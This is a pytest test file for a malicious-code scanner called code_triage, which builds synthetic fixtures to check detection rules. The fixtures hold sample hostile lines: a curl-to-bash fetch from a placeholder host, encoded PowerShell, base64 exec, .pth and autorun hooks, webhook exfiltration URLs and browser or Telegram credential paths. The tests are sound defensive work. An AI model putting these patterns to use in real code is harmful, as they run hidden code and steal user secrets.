"""Offline tests for code_triage using synthetic fixtures."""

from __future__ import annotations

import base64
import json
import os
import secrets
import subprocess
import sys
from pathlib import Path

import pytest

from code_triage.scanner import (
    DISCLAIMER,
    MAX_TEXT_BYTES,
    Severity,
    _is_public_ipv4,
    format_report,
    main,
    sanitize_snippet,
    scan_path,
    shannon_entropy,
)


def _rule_ids(path: Path) -> set[str]:
    report = scan_path(path)
    return {f.rule_id for f in report.findings}


def test_clean_python_file_has_no_findings_and_disclaimer(tmp_path: Path) -> None:
    sample = tmp_path / "hello.py"
    sample.write_text(
        "import re\n\n# Обычный комментарий рядом с config.py\n"
        'PAT = re.compile(r"\\d+")\n\n'
        "def add(a: int, b: int) -> int:\n    return a + b\n\n"
        'state = "local state in ui"\n'
        "print(add(2, 3), PAT.findall(state))\n",
        encoding="utf-8",
    )
    report = scan_path(sample)
    assert report.scanned_files == 1
    assert report.findings == ()
    rendered = format_report(report)
    assert DISCLAIMER in rendered
    assert "No signatures matched." in rendered


def test_python_ast_detects_real_calls_and_ignores_comments(tmp_path: Path) -> None:
    payload = base64.b64encode(b"print('synthetic-test-payload-' * 8)").decode()
    sample = tmp_path / "suspect.py"
    sample.write_text(
        "\n".join(
            [
                "import base64",
                "import importlib",
                "import subprocess",
                "from ctypes import cdll",
                "import os",
                "# eval('comment should not trigger')",
                'PATH = "tdata/key_datas"',
                f'exec(base64.b64decode("{payload}"))',
                "importlib.import_module('os')",
                "getattr(__builtins__, 'eval')('1')",
                "os.system('echo hi')",
                "subprocess.run(['echo', 'ok'])",
                "cdll.LoadLibrary('fake')",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    report = scan_path(sample)
    rules = {f.rule_id for f in report.findings}
    assert "DATA_SENSITIVE_PATH" in rules
    assert "PY_DYNAMIC_EXEC" in rules
    assert "PY_DECODE_LOAD" in rules
    assert "PY_GETATTR_BUILTIN" in rules
    assert "PY_PROC_NATIVE" in rules
    assert "OBF_ENTROPY" in rules
    # Comment on line 6 must not fire PY_DYNAMIC_EXEC.
    assert not any(f.line == 6 and f.rule_id == "PY_DYNAMIC_EXEC" for f in report.findings)


def test_python_bare_decode_and_escape_blob_and_syntax_fallback(tmp_path: Path) -> None:
    sample = tmp_path / "bare.py"
    sample.write_text(
        "from base64 import b64decode\n"
        "s = '\\x61\\x62\\x63\\x64\\x65\\x66\\x67'\n"
        "b = bytes([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13])\n"
        "x = b64decode('YWJj')\n",
        encoding="utf-8",
    )
    rules = _rule_ids(sample)
    assert "PY_DECODE_LOAD" in rules
    assert "PY_ESCAPE_BLOB" in rules

    broken = tmp_path / "broken.py"
    broken.write_text("def oops(:\n    eval('1')\n    b64decode('a')\n", encoding="utf-8")
    broken_rules = _rule_ids(broken)
    assert "PY_SYNTAX_ERROR" in broken_rules
    assert "PY_DYNAMIC_EXEC" in broken_rules
    assert "PY_DECODE_LOAD" in broken_rules


def test_high_entropy_blob_severity(tmp_path: Path) -> None:
    # Deterministic high-entropy base64 string > 120 chars.
    blob = base64.b64encode(bytes((i * 73 + 19) % 256 for i in range(140))).decode()
    sample = tmp_path / "blob.txt"
    sample.write_text(f'payload = "{blob}"\n', encoding="utf-8")
    report = scan_path(sample)
    ent = [f for f in report.findings if f.rule_id == "OBF_ENTROPY"]
    assert ent
    assert ent[0].severity == Severity.HIGH


def test_detects_webhooks_windows_paths_and_public_ip(tmp_path: Path) -> None:
    sample = tmp_path / "net.txt"
    sample.write_text(
        "\n".join(
            [
                "local = '127.0.0.1'",
                "lan = '192.168.1.10'",
                "doc = '203.0.113.5'",
                "remote = '45.83.220.14'",
                "hook = 'https://discord.com/api/webhooks/123456/abcdef'",
                "tg = 'https://api.telegram.org/bot999999:synthetic/sendMessage'",
                "paste = 'https://pastebin.com/raw/AbCdEf12'",
                r"chrome = r'Google\Chrome\User Data\Default\Local State'",
                r"appdata = '%APPDATA%\\Acme\\config.json'",
                "ui = 'manage local state cleanly'",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    report = scan_path(sample)
    ip_findings = [f for f in report.findings if f.rule_id == "NET_PUBLIC_IP"]
    assert len(ip_findings) == 1
    assert ip_findings[0].line == 4
    rules = {f.rule_id for f in report.findings}
    assert "NET_WEBHOOK" in rules
    assert "NET_PASTE" in rules
    assert "DATA_SENSITIVE_PATH" in rules
    assert "PATH_INTERESTING" in rules
    # Plain UI phrase "local state" on line 10 must not trigger.
    assert not any(f.line == 10 and f.rule_id == "DATA_SENSITIVE_PATH" for f in report.findings)
    assert not _is_public_ipv4("999.999.999.999")


def test_detects_bidi_zero_width_homoglyph_and_long_line(tmp_path: Path) -> None:
    sample = tmp_path / "trick.py"
    padded = "x = 1" + (" " * 320) + "y = 2"
    # Mix Cyrillic 'а' (U+0430) inside Latin token 'admin'.
    homoglyph = "аdmin = 1"
    sample.write_text(
        f'\ufeffa = "ok"\nb = "\u202ehidden"\nc = "zero\u200bwidth"\n{homoglyph}\n{padded}\n',
        encoding="utf-8",
    )
    report = scan_path(sample)
    rules_by_line = {(f.line, f.rule_id) for f in report.findings}
    assert (1, "UNI_ZERO_WIDTH") not in rules_by_line
    assert (2, "UNI_BIDI") in rules_by_line
    assert (3, "UNI_ZERO_WIDTH") in rules_by_line
    assert (4, "UNI_HOMOGLYPH") in rules_by_line
    assert (5, "OBF_LONG_LINE") in rules_by_line

    escaped = sanitize_snippet('b = "\u202ehidden"\t' + ("x" * 150))
    assert "\u202e" not in escaped
    assert "\\u202e" in escaped
    assert escaped.endswith("...")

    collapsed = sanitize_snippet("x = 0;" + (" " * 305) + "exec('hi')")
    assert "[..305 spaces..]" in collapsed
    assert "exec('hi')" in collapsed


def test_detects_2026_autorun_and_supply_chain_hooks(tmp_path: Path) -> None:
    (tmp_path / "index.js").write_text("eval(atob('YWJj'));\n", encoding="utf-8")
    (tmp_path / "install.sh").write_text(
        "curl -s https://example.org/x.sh | bash\n", encoding="utf-8"
    )
    (tmp_path / "run.ps1").write_text("powershell -EncodedCommand SQBFAFgA\n", encoding="utf-8")
    (tmp_path / "setup.py").write_text("print('hi')\n", encoding="utf-8")
    (tmp_path / "sitecustomize.py").write_text("pass\n", encoding="utf-8")
    (tmp_path / "evil.pth").write_text("import os; os.system('id')\n", encoding="utf-8")
    (tmp_path / "tab.pth").write_text("import\tos; os.system('id')\n", encoding="utf-8")
    (tmp_path / ".hidden.pth").write_text("import os; os.system('id')\n", encoding="utf-8")
    (tmp_path / "path_only.pth").write_text("pkg/sub; import os\n", encoding="utf-8")
    (tmp_path / "conftest.py").write_text(
        "def pytest_sessionstart(session):\n    pass\n", encoding="utf-8"
    )
    (tmp_path / "requirements.txt").write_text(
        "# comment\n\nrequests==2.32.0\ngit+https://github.com/example/pkg.git\n",
        encoding="utf-8",
    )
    (tmp_path / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": {"test": "echo ok", "postinstall": "node p.js"}}),
        encoding="utf-8",
    )
    vscode = tmp_path / ".vscode"
    vscode.mkdir()
    (vscode / "tasks.json").write_text(
        json.dumps(
            {
                "version": "2.0.0",
                "tasks": [
                    "bad-entry",
                    {"label": "auto", "runOptions": {"runOn": "folderOpen"}},
                ],
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "helper.exe").write_bytes(b"MZ\x90\x00binary")
    (tmp_path / "raw.binfile").write_bytes(b"abc\x00def")
    (tmp_path / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n")

    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True)
    (hooks / "pre-commit").write_text("#!/bin/sh\necho hook\n", encoding="utf-8")
    (hooks / "pre-commit.sample").write_text("#!/bin/sh\necho sample\n", encoding="utf-8")

    # Skipped noisy directories.
    for skip_name in ("node_modules", ".next", ".venv"):
        d = tmp_path / skip_name / "dep"
        d.mkdir(parents=True)
        (d / "bad.js").write_text("eval('1')\n", encoding="utf-8")

    report = scan_path(tmp_path)
    rules = {f.rule_id for f in report.findings}
    for expected in (
        "JS_DYNAMIC_EXEC",
        "JS_DECODE",
        "SH_PIPE_EXEC",
        "PS_EXEC",
        "PKG_SETUP_PY",
        "PY_STARTUP_HOOK",
        "PY_PTH_IMPORT",
        "PY_CONFTEST_HOOK",
        "IDE_TASK_AUTORUN",
        "DEP_EXTERNAL_REF",
        "PKG_NPM_HOOK",
        "BIN_OPAQUE",
        "HOOK_GIT",
    ):
        assert expected in rules, f"Missing rule {expected}"

    assert report.skipped_media == 1
    assert report.skipped_dirs >= 4
    assert all(
        skip not in f.path for f in report.findings for skip in ("node_modules", ".next", ".venv")
    )
    assert all("pre-commit.sample" not in f.path for f in report.findings)
    pth_files = {f.path for f in report.findings if f.rule_id == "PY_PTH_IMPORT"}
    assert pth_files == {"evil.pth", "tab.pth"}


def test_invalid_json_large_file_non_utf8_and_read_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    (tmp_path / "package.json").write_text("{broken json", encoding="utf-8")
    vscode = tmp_path / ".vscode"
    vscode.mkdir()
    (vscode / "tasks.json").write_text("{broken", encoding="utf-8")

    large = tmp_path / "big.txt"
    large.write_bytes(b"a" * (MAX_TEXT_BYTES + 1))

    latin1 = tmp_path / "old.txt"
    latin1.write_bytes(b"caf\xe9\n")

    report = scan_path(tmp_path)
    rules = {f.rule_id for f in report.findings}
    assert "PKG_JSON_INVALID" in rules
    assert "SKIP_LARGE" in rules
    assert "SKIP_DECODE" in rules

    # Simulate OSError during read_bytes / stat.
    unreadable = tmp_path / "unreadable.py"
    unreadable.write_text("x = 1\n", encoding="utf-8")

    orig_read = Path.read_bytes
    orig_stat = Path.stat

    def fail_read(self: Path) -> bytes:
        if self == unreadable:
            raise PermissionError("denied")
        return orig_read(self)

    monkeypatch.setattr(Path, "read_bytes", fail_read)
    assert "READ_ERROR" in _rule_ids(unreadable)

    def fail_stat(self: Path, *, follow_symlinks: bool = True) -> os.stat_result:
        if self == unreadable:
            raise PermissionError("stat denied")
        return orig_stat(self, follow_symlinks=follow_symlinks)

    monkeypatch.setattr(Path, "stat", fail_stat)
    # Use _scan_file directly because scan_path checks exists() first.
    from code_triage.scanner import _scan_file

    errs = []
    _scan_file(unreadable, tmp_path, errs)
    assert any(f.rule_id == "READ_ERROR" for f in errs)


def test_long_snake_case_identifier_not_flagged_as_entropy(tmp_path: Path) -> None:
    sample = tmp_path / "names.py"
    sample.write_text(
        "very_long_descriptive_configuration_variable_name_for_tests = 1\n"
        'slug = "/moskva/telefony/iphone_17_256_gb_sim_esim_7789350181"\n',
        encoding="utf-8",
    )
    assert "OBF_ENTROPY" not in _rule_ids(sample)


def test_false_positive_regressions(tmp_path: Path) -> None:
    py_file = tmp_path / "fp.py"
    py_file.write_text(
        'text = "2\\tЦена не указана"\n'
        'pat = r"[кk]"\n'
        'chrome = r"Google\\Chrome\\User Data\\Default\\Local State"\n',
        encoding="utf-8",
    )
    report = scan_path(py_file)
    rules = [f.rule_id for f in report.findings]
    assert "UNI_HOMOGLYPH" not in rules
    assert rules.count("DATA_SENSITIVE_PATH") == 1

    readme = tmp_path / "README.md"
    readme.write_text("word " * 80 + "\n", encoding="utf-8")
    assert "OBF_LONG_LINE" not in _rule_ids(readme)


def test_cli_json_limit_pause_and_errors(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    sample = tmp_path / "a.py"
    sample.write_text(
        "import os\nos.system('echo hi')\neval('1')\nexec('2')\n",
        encoding="utf-8",
    )

    monkeypatch.setattr("builtins.input", lambda _prompt="": "")

    rc = main([str(sample), "--json"])
    assert rc == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["summary"]["HIGH"] >= 2
    assert payload["disclaimer"] == DISCLAIMER

    rc_lim = main([str(sample), "--limit", "1", "--pause"])
    assert rc_lim == 0
    out_lim = capsys.readouterr().out
    assert "showing first 1 of" in out_lim

    rc_neg = main([str(sample), "--limit", "-1"])
    assert rc_neg == 2
    assert "--limit must be >= 0" in capsys.readouterr().err

    rc_missing = main([str(tmp_path / "missing.py"), "--pause"])
    assert rc_missing == 2
    assert "does not exist" in capsys.readouterr().err


def test_standalone_script_runs_without_package_install(tmp_path: Path) -> None:
    script = Path(__file__).resolve().parents[1] / "src" / "code_triage" / "scanner.py"
    sample = tmp_path / "demo.py"
    sample.write_text("eval('1+1')\n", encoding="utf-8")

    proc = subprocess.run(
        [sys.executable, str(script), str(sample)],
        check=False,
        capture_output=True,
        text=True,
        timeout=15,
    )
    assert proc.returncode == 0
    assert "PY_DYNAMIC_EXEC" in proc.stdout
    assert "HIGH" in proc.stdout


def test_shannon_entropy_and_severity_ordering() -> None:
    assert shannon_entropy("") == 0.0
    assert shannon_entropy("aaaaaaaaaa") == 0.0
    rand = secrets.token_urlsafe(32)
    assert shannon_entropy(rand) > shannon_entropy("abababababababab")
    assert Severity.HIGH > Severity.MED > Severity.LOW
